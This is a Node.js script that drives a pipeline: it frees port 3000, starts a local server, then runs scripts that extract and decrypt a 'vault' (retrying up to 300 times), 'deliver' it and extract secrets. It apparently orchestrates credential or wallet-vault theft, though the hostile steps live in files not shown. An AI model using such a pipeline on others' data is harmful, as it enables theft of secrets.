const { execSync, spawn } = require('child_process');
const path = require('path');
const fs = require('fs');
const os = require('os');
const http = require('http');

// Function to kill process on port 3000
function killProcessOnPort(port) {
    try {
        console.log(`🔧 Checking for processes on port ${port}...`);
        
        // Find process using the port
        const result = execSync(`netstat -ano | findstr :${port}`, { encoding: 'utf8' });
        const lines = result.trim().split('\n');
        
        for (const line of lines) {
            if (line.includes('LISTENING')) {
                const parts = line.trim().split(/\s+/);
                const pid = parts[parts.length - 1];
                
                if (pid && pid !== '0') {
                    console.log(`🔄 Killing process ${pid} on port ${port}...`);
                    try {
                        execSync(`taskkill /PID ${pid} /F`, { stdio: 'pipe' });
                        console.log(`✅ Process ${pid} killed successfully`);
                    } catch (killError) {
                        console.log(`⚠️ Could not kill process ${pid}: ${killError.message}`);
                    }
                }
            }
        }
        
        // Wait a moment for the port to be freed
        setTimeout(() => {}, 1000);
        
    } catch (error) {
        // No process found on port, which is fine
        console.log(`✅ No processes found on port ${port}`);
    }
}

console.log('🚀 Starting full automation pipeline...\n');

// Function to wait for server to be up
function waitForServer(url, timeout = 10000) {
  return new Promise((resolve, reject) => {
    const start = Date.now();
    const check = () => {
      http.get(url, (res) => {
        if (res.statusCode === 200 || res.statusCode === 404) {
          resolve();
        } else {
          retry();
        }
      }).on('error', retry);
    };

    const retry = () => {
      if (Date.now() - start > timeout) {
        reject(new Error('Server did not respond in time'));
      } else {
        setTimeout(check, 500);
      }
    };

    check();
  });
}

// Function to run decryption with retry logic
function runDecryption() {
  let maxRetries = 300;
  let attempt = 0;
  
  while (attempt < maxRetries) {
    attempt++;
    // console.log(`\n🔐 Running decryptor (attempt ${attempt}.`);
    
    try {
      execSync('node decryption.js', { stdio: 'inherit' });
      console.log('✅ Decryption completed successfully!');
      return true; // Success
    } catch (err) {
      console.log(`❌ Decryption failed (attempt ${attempt}/${maxRetries})`);
      
      if (attempt < maxRetries) {
        console.log('🔄 Retrying decryption...\n');
      } else {
        console.log('❌ Maximum decryption retry attempts reached.');
        return false; // Failed
      }
    }
  }
  
  return false;
}

(async () => {
  let serverProcess = null;
  
  try {
    // 1. Kill any existing process on port 3000 first
    killProcessOnPort(3000);
    
    // 2. Start the Express server in background
    console.log('🌐 Starting Express server...');
    serverProcess = spawn('node', ['web_server.js'], {
      detached: false, // Don't detach so we can manage it
      stdio: 'pipe',   // Capture output
    });

    // Handle server output
    serverProcess.stdout.on('data', (data) => {
      console.log(`[Server] ${data.toString().trim()}`);
    });

    serverProcess.stderr.on('data', (data) => {
      console.error(`[Server Error] ${data.toString().trim()}`);
    });

    // Handle server exit
    serverProcess.on('exit', (code) => {
      if (code !== 0) {
        console.error(`❌ Server exited with code ${code}`);
      }
    });

    // 2. Wait until server is up
    process.stdout.write('⏳ Waiting for server to be ready...');
    await waitForServer('http://localhost:3000');
    console.log(' ✅ Server ready\n');

    // 3. Run extractor
    console.log('🔍 Running extractor...');
    execSync('node extraction.js', { stdio: 'inherit' });

    // 4. Run decryptor with retry logic
    const decryptionSuccess = runDecryption();
    
    if (!decryptionSuccess) {
      throw new Error('Decryption failed after maximum retry attempts');
    }

    // 5. Check decrypted vault exists
    const vaultPath = path.join(os.tmpdir(), 'decrypted_vault.json');
    if (!fs.existsSync(vaultPath)) {
      throw new Error(`Decrypted vault not found at ${vaultPath}`);
    }

    // 6. Run delivery
    console.log('\n📦 Delivering vault...');
    execSync('node delivery.js', { stdio: 'inherit' });

    // 7. Run extract_secrets.js
    console.log('\n🔑 Extracting secrets...');
    execSync('node extract_secrets.js', { stdio: 'inherit' });

    console.log('\n✅ Automation pipeline completed successfully.');
    console.log('🌐 Server is still running at http://localhost:3000');
    console.log('🛑 Press Ctrl+C to stop the server');

    // Keep the process alive
    process.on('SIGINT', () => {
      console.log('\n🛑 Shutting down...');
      if (serverProcess) {
        serverProcess.kill('SIGINT');
      }
      process.exit(0);
    });

    // Keep the main process alive
    await new Promise(() => {}); // This keeps the process running indefinitely

  } catch (err) {
    console.error('\n❌ Automation failed:', err.message);
    if (serverProcess) {
      serverProcess.kill('SIGINT');
    }
    process.exit(1);
  }
})();
